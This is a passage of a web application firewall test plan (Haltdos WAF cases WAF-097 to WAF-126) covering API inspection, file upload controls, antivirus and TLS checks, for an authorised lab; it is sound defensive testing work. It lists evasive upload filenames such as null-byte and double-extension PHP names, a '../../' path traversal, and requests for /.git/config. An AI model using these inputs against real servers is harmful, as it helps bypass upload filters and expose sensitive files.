#### WAF-097: REST API: baseline and inspection

**Test Case ID:** WAF-097

**Feature:** REST API: baseline and inspection

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf

**Objective:** Verify REST requests are inspected like web traffic.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Profile Application Type = WEB SERVICE; echo API at /api/items.

**Test Procedure:**

1. Send a baseline legitimate request (`curl -ski "https://<WAF>/search?q=hello"`). Record status, headers, body hash and response time.
2. `curl -ski -X POST -H "Content-Type: application/json" -d '{"name":"x"}' https://<WAF>/api/items`.
3. POST SQLi/XSS in JSON strings; PUT and DELETE with payloads.
4. Check the backend access/echo log: did the request reach the origin?
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Legitimate JSON passes; malicious JSON is mitigated; events record the API URI.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-098: JSON Policy limits

**Test Case ID:** WAF-098

**Feature:** JSON Policy limits

**Edition:** P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/json_policy

**Objective:** Verify Maximum Children (100), Key Name Length (1000), Property Value Length (1000), Depth (100) and Policy Mode.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. JSON Policy limits lowered in lab (children 5, depth 3, key 10, value 20).

**Test Procedure:**

1. POST valid JSON within limits.
2. POST objects with 6 keys, depth 4, key of 11 chars, value of 21 chars (one test each).
3. Switch STRICT/RELAX and POST JSON5 (comments/trailing commas).
4. Send `Content-Type: application/json; charset=utf-8` and `text/json`.

**Expected Result:**
Over-limit JSON is dropped; STRICT rejects JSON5, RELAX accepts. Docs show conflicting min/max text: record actual limits.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-099: XML Policy limits

**Test Case ID:** WAF-099

**Feature:** XML Policy limits

**Edition:** P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/xml_policy

**Objective:** Verify Maximum Children/Depth/Attributes/Node Name/Node Value/Attribute Name/Attribute Value.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Lower the limits in lab.

**Test Procedure:**

1. POST valid XML.
2. Exceed each limit with a generated document (one per limit).
3. Send with `application/xml`, `text/xml`, `application/soap+xml`.
4. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Each violation is dropped and logged; valid XML passes.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-100: Malformed JSON handling

**Test Case ID:** WAF-100

**Feature:** Malformed JSON handling

**Edition:** P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/json_policy

**Objective:** Verify behaviour for invalid JSON.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Missing brace: `{"a":1`.
2. Trailing comma, single quotes, duplicate keys.
3. UTF-8 BOM and invalid UTF-8.
4. Empty body with JSON content-type.
5. Check the backend access/echo log: did the request reach the origin?
6. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Invalid JSON is rejected by the WAF or passes through; record exactly which (docs silent).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-101: Malformed XML handling

**Test Case ID:** WAF-101

**Feature:** Malformed XML handling

**Edition:** P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/xml_policy

**Objective:** Verify behaviour for invalid XML.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Unclosed tag; mismatched tags.
2. Invalid encoding declaration.
3. Empty body with XML content-type.
4. Check the backend access/echo log: did the request reach the origin?
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Behaviour recorded; invalid XML should not crash or hang the WAF.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-102: Allowed MIME / content types

**Test Case ID:** WAF-102

**Feature:** Allowed MIME / content types

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/web_policy

**Objective:** Verify Allowed MIME Types (defaults include urlencoded, multipart, xml, soap, amf, json, octet-stream, text/plain, text/html).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. POST with each allowed type (pass).
2. POST with `application/x-yaml`, `image/svg+xml`, `application/x-www-form-urlencoded; charset=utf-7`, missing Content-Type.
3. Remove JSON from the list; POST JSON.

**Expected Result:**
Types outside the list are dropped; removed type is dropped.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-103: User Groups: API authentication

**Test Case ID:** WAF-103

**Feature:** User Groups: API authentication

**Edition:** NOT STATED (User Groups)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/usergroups

**Objective:** Verify Basic Auth, Key Auth, JWT and HMAC authentication for API requests.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. User Group created and assigned in profile Settings > User Groups; Hide Credentials noted.

**Test Procedure:**

1. Call API without credentials.
2. Call with valid Basic/Key/JWT credentials.
3. Call with wrong password, expired JWT, wrong HMAC.
4. Check whether credentials are stripped before proxying (Hide Credentials).
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Only valid credentials reach the origin; others are rejected and logged. JWT algorithms HS256/HS512/RS256/RS512 per docs.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-104: API rate limiting per endpoint

**Test Case ID:** WAF-104

**Feature:** API rate limiting per endpoint

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/ratelimit_rules

**Objective:** Verify per-URI rate limit on an API.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Rate Limit Rule on `/api/items` (rate 5, burst 10).

**Test Procedure:**

1. Call /api/items 8 times/s for 10 s.
2. Call /api/other at the same rate.
3. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Only the limited endpoint is throttled; others are unaffected.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-105: WebSocket protection

**Test Case ID:** WAF-105

**Feature:** WebSocket protection

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/Setting/operational/

**Objective:** Verify WebSocket proxying and inspection.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Profile Application Type = WEB SOCKET; listener Web-socket Enabled = Enable; `wscat`/websocat available.

**Test Procedure:**

1. Connect `wscat -c wss://<WAF>/ws`; send a normal message.
2. Send an XSS/SQLi text frame.
3. Send an oversized frame.
4. Keep idle beyond timeouts.
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Handshake succeeds; malicious frames are inspected/mitigated or recorded as a gap (docs mention WebSocket protection but not detection details).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-106: API response inspection / data leakage

**Test Case ID:** WAF-106

**Feature:** API response inspection / data leakage

**Edition:** E (response filtering)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/response_rules

**Objective:** Verify API responses can be inspected and altered.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. API returns `{"card":"4111111111111111"}`.

**Test Procedure:**

1. Fetch via origin and via WAF.
2. Add a Response Rule (REPLACE) for card numbers.
3. Compare JSON validity after replacement.

**Expected Result:**
Sensitive value replaced and JSON stays valid.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-107: API abuse patterns (enumeration, replay)

**Test Case ID:** WAF-107

**Feature:** API abuse patterns (enumeration, replay)

**Edition:** NOT VERIFIED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/ratelimit_rules

**Objective:** Document protection against enumeration/abuse using available tools.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Enumerate `/api/users/1..200`.
2. Replay the same signed request 50 times.
3. Check if rate limit/behaviour rules throttle this.
4. Record that no dedicated API abuse engine is documented.

**Expected Result:**
Throttling only if a rate/behavior rule exists; findings feed Section 14.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-108: API discovery with Swagger upload (positive model)

**Test Case ID:** WAF-108

**Feature:** API discovery with Swagger upload (positive model)

**Edition:** E (v7 page)

**Documentation Reference:** https://docs.haltdos.com/v7/enterprise/waf/listener/discovery

**Objective:** Verify Discovery learns/accepts API schemas and enforces parameter types.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Swagger/OpenAPI file; Learning enabled.

**Test Procedure:**

1. Upload the Swagger file in Discovery.
2. Deploy learning.
3. Send a call with a wrong parameter type (e.g. string for INTEGER).
4. Send an unknown parameter.

**Expected Result:**
Invalid parameters are mitigated per profile; valid calls pass. Parameter types include INTEGER, STRING, EMAIL, CREDIT_CARD, SOCIAL_SECURITY_NUMBER etc.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

## 9.7 File Upload and Antivirus (Area G)

EICAR and other test files must only be used in an isolated, authorized lab environment.

#### WAF-109: Restricted File Upload list

**Test Case ID:** WAF-109

**Feature:** Restricted File Upload list

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/web_policy

**Objective:** Verify default Restricted File Upload extensions are blocked (default list includes exe, sh, py, php, html, pdf, doc...).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Upload endpoint `/upload` (multipart).

**Test Procedure:**

1. Upload `a.txt`... note txt is in the default restricted list: record result.
2. Upload `a.jpg` (allowed).
3. Upload `a.php`, `a.exe`, `a.sh`.
4. Remove `pdf` from the list; upload a pdf.
5. Check the backend access/echo log: did the request reach the origin?
6. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Restricted extensions are blocked/dropped; allowed types pass.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-110: Upload extension evasion

**Test Case ID:** WAF-110

**Feature:** Upload extension evasion

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/web_policy

**Objective:** Verify extension filtering against tricks.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Harmless files only.

**Test Procedure:**

1. `shell.php.jpg`, `shell.jpg.php`.
2. `shell.PhP`, `shell.php%00.jpg`, `shell.php.`, `shell.php ` (trailing space).
3. `shell.pHp5`, `.phtml`.
4. filename with path `../../x.php`.

**Expected Result:**
All executable variants are blocked; false positives (e.g. `report.final.jpg`) pass.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-111: Requests for restricted extensions on the server

**Test Case ID:** WAF-111

**Feature:** Requests for restricted extensions on the server

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/web_policy

**Objective:** Verify Restricted Extension list (bak, config, ini, sql, log, git, sh...) blocks access to sensitive files.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Origin has dummy files `db.bak`, `web.config`, `x.sql`.

**Test Procedure:**

1. Request each dummy file.
2. Request `/.git/config`.
3. Request the same with mixed case and `%2e`.
4. Check the backend access/echo log: did the request reach the origin?

**Expected Result:**
All blocked before the origin.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-112: Upload MIME validation

**Test Case ID:** WAF-112

**Feature:** Upload MIME validation

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/policy/web_policy

**Objective:** Verify behaviour when file content type and extension disagree.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Upload `a.jpg` with `Content-Type: application/x-php`.
2. Upload a PHP body named `a.jpg` with `image/jpeg`.
3. Upload with an unlisted multipart part Content-Type.
4. Check the backend access/echo log: did the request reach the origin?

**Expected Result:**
Record whether the WAF validates MIME (listed MIME types apply to request Content-Type) and whether content sniffing occurs.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-113: Upload size limit

**Test Case ID:** WAF-113

**Feature:** Upload size limit

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/Setting/operational/

**Objective:** Verify uploads above Maximum HTTP Body Size are rejected.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Body size 1 MB in lab.

**Test Procedure:**

1. Upload 500 KB.
2. Upload 2 MB.
3. Upload using chunked encoding.

**Expected Result:**
Oversize uploads are rejected before the origin.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-114: Internal antivirus: EICAR

**Test Case ID:** WAF-114

**Feature:** Internal antivirus: EICAR

**Edition:** E (AV Scanning)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/anti_virus

**Objective:** Verify built-in AV drops EICAR test files.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Antivirus Mode = INTERNAL; EICAR file (68-byte standard test string) only in isolated lab.

**Test Procedure:**

1. Upload a clean file (pass).
2. Upload `eicar.com` as `eicar.txt` and `eicar.zip`.
3. Check the event ('AV Scan drops').
4. Check the backend access/echo log: did the request reach the origin?
5. Set mode DISABLED and repeat.

**Expected Result:**
EICAR is dropped and logged as AV Scan drop; clean file passes; with DISABLED the EICAR reaches the origin.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-115: External AV via ICAP

**Test Case ID:** WAF-115

**Feature:** External AV via ICAP

**Edition:** E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/anti_virus

**Objective:** Verify ICAP integration (REQMOD) and timeouts.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. ICAP server (e.g. c-icap + ClamAV); IP, Port (1344 default per text; 1334 shown on page), Service Name `icap://<ip>/<name>/`.

**Test Procedure:**

1. Set mode EXTERNAL and configure ICAP.
2. Upload EICAR and clean files.
3. Stop the ICAP server and upload (observe fail-open/closed).
4. Set ICAP Request Timeout (default 800 ms) low with a large file.

**Expected Result:**
Malware dropped; failure behaviour recorded.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-116: Secure upload end-to-end (KB 1008)

**Test Case ID:** WAF-116

**Feature:** Secure upload end-to-end (KB 1008)

**Edition:** E

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1008

**Objective:** Verify the combined policy: extension list + body size + AV.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Web Policy extension list, body size limit, AV enabled.

**Test Procedure:**

1. Upload valid image (pass).
2. Upload oversize, restricted-extension and EICAR files.
3. Review Incidents for each distinct reason.

**Expected Result:**
Each violation is stopped at the correct control with a distinguishable reason.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-117: Form Rule file validation

**Test Case ID:** WAF-117

**Feature:** Form Rule file validation

**Edition:** P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/rules/form_rules

**Objective:** Verify FILE_EXTENSION, MIN_FILE_SIZE and MAX_FILE_SIZE validation.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Form Rule on `/upload` field `file` (jpg/png, 1 KB-1 MB).

**Test Procedure:**

1. Upload a valid 100 KB png (pass).
2. Upload a pdf.
3. Upload 2 KB-too-small and 2 MB-too-large files.

**Expected Result:**
Invalid files are mitigated; valid pass.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

## 9.8 SSL/TLS and Certificate Security (Area H)

#### WAF-118: SSL offloading and certificate assignment

**Test Case ID:** WAF-118

**Feature:** SSL offloading and certificate assignment

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/ssl_management/

**Objective:** Verify TLS is terminated at the WAF.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Certificate uploaded (KB 1028); Enable SSL Offloading = Enable.

**Test Procedure:**

1. `openssl s_client -connect <WAF>:443 -servername <host>` and inspect the chain.
2. Browse the site; check the padlock.
3. Check origin sees HTTP or HTTPS depending on config.

**Expected Result:**
Valid certificate served; chain complete; app works.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-119: TLS protocol versions

**Test Case ID:** WAF-119

**Feature:** TLS protocol versions

**Edition:** Documented as Upstream SSL Protocols; client side NOT STATED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/ssl_management/

**Objective:** Verify which TLS versions the listener accepts.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Lab only; `testssl.sh` or `nmap --script ssl-enum-ciphers`.

**Test Procedure:**

1. `openssl s_client -tls1 / -tls1_1 / -tls1_2 / -tls1_3` against the WAF.
2. Run `testssl.sh https://<WAF>`.
3. Change Upstream SSL Protocols (v9) to TLSv1.2 only and retest origin-side with a lab origin that logs versions.
4. Record SSLv3 and TLS1.0/1.1 results.

**Expected Result:**
Document accepted versions; SSLv2/SSLv3 and legacy TLS should not be accepted in a hardened setup. Professional docs list no TLS version control: record.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-120: Cipher suite profile: Modern / Intermediate / Old / Custom

**Test Case ID:** WAF-120

**Feature:** Cipher suite profile: Modern / Intermediate / Old / Custom

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/ssl_management/

**Objective:** Verify cipher sets change with the selected profile.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Scan with `nmap --script ssl-enum-ciphers -p 443 <WAF>` under each profile (default Intermediate).
2. Check for RC4, 3DES, export, NULL, CBC-only and weak DH.
3. Select Custom and restrict to one AEAD suite; test a client without support.

**Expected Result:**
Cipher lists match profile; weak suites absent under Modern/Intermediate.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-121: Invalid certificate handling

**Test Case ID:** WAF-121

**Feature:** Invalid certificate handling

**Edition:** NOT VERIFIED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/ssl_management/

**Objective:** Observe behaviour with wrong-host and self-signed certificates on listener and upstream.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Lab certs.

**Test Procedure:**

1. Install a certificate with the wrong CN/SAN; browse.
2. Point upstream at an origin with a self-signed cert and check proxying.
3. Check Incidents for Error events.

**Expected Result:**
Clients see a certificate warning; upstream validation behaviour recorded (docs silent).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-122: Expired certificate handling

**Test Case ID:** WAF-122

**Feature:** Expired certificate handling

**Edition:** NOT VERIFIED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/ssl_management/

**Objective:** Observe behaviour with an expired certificate.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Lab-issued expired certificate (or fake time on a lab client).

**Test Procedure:**

1. Assign the expired cert to a test listener.
2. Browse and curl (`curl -v`).
3. Check platform alarms/notifications for expiry (if configured).

**Expected Result:**
Clients reject the cert; record any WAF alert.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-123: Client certificate authentication

**Test Case ID:** WAF-123

**Feature:** Client certificate authentication

**Edition:** E (Client Certificate access Mgmt)

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/ssl_management/

**Objective:** Verify Client Certificate Verification Enabled/Optional/Disabled and Invalid Client Certificate Action.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Lab CA, client cert, revoked cert, CRL; forwarding header names configured.

**Test Procedure:**

1. Enabled: connect with no cert, valid cert, revoked cert (with CRL), cert from another CA.
2. Optional: confirm requests without cert pass.
3. Set Invalid Client Certificate Action to Redirect/Tarpit/Custom Response/Terminate and test.
4. Origin log: confirm Subject/Issuer/Serial/Fingerprint headers are forwarded; verify clients cannot spoof them.

**Expected Result:**
Valid certs pass; invalid ones follow the configured action; forwarded headers reflect the cert and cannot be spoofed.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-124: HTTP to HTTPS redirect (KB 1001 / 1020)

**Test Case ID:** WAF-124

**Feature:** HTTP to HTTPS redirect (KB 1001 / 1020)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1001

**Objective:** Verify HTTP traffic is redirected or refused.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Port 80 and 443 listeners; Redirectional rule from http:// to https://.

**Test Procedure:**

1. `curl -sI http://<WAF>/path?x=1`.
2. Test with 301, 302, 307, 308.
3. Test HSTS header via Header Rule.
4. Test redirection of POST.

**Expected Result:**
Redirect to https keeps path/query; HTTP never serves content; HTTPS redirect setting is not a single documented toggle: record the method used.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-125: Upstream TLS (encrypt traffic to origin)

**Test Case ID:** WAF-125

**Feature:** Upstream TLS (encrypt traffic to origin)

**Edition:** P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/ssl_management/

**Objective:** Verify WAF-to-origin encryption and protocol/cipher selection.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. HTTPS origin with logging of TLS version.

**Test Procedure:**

1. Enable Encrypt Traffic to Upstream; set origin port 443.
2. Restrict Upstream SSL Protocols to TLSv1.2/1.3.
3. Check origin TLS version and cipher in logs.
4. Break origin cert and observe.

**Expected Result:**
Origin sees TLS from the WAF with the selected version; failures logged as ERROR events.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-126: HTTPS inspection and decryption (KB 1071/1077)

**Test Case ID:** WAF-126

**Feature:** HTTPS inspection and decryption (KB 1071/1077)

**Edition:** NOT STATED

**Documentation Reference:** https://docs.haltdos.com/kb/waf/kb-1077

**Objective:** Verify the WAF inspects encrypted payloads and that decrypted traffic can be analysed for troubleshooting.

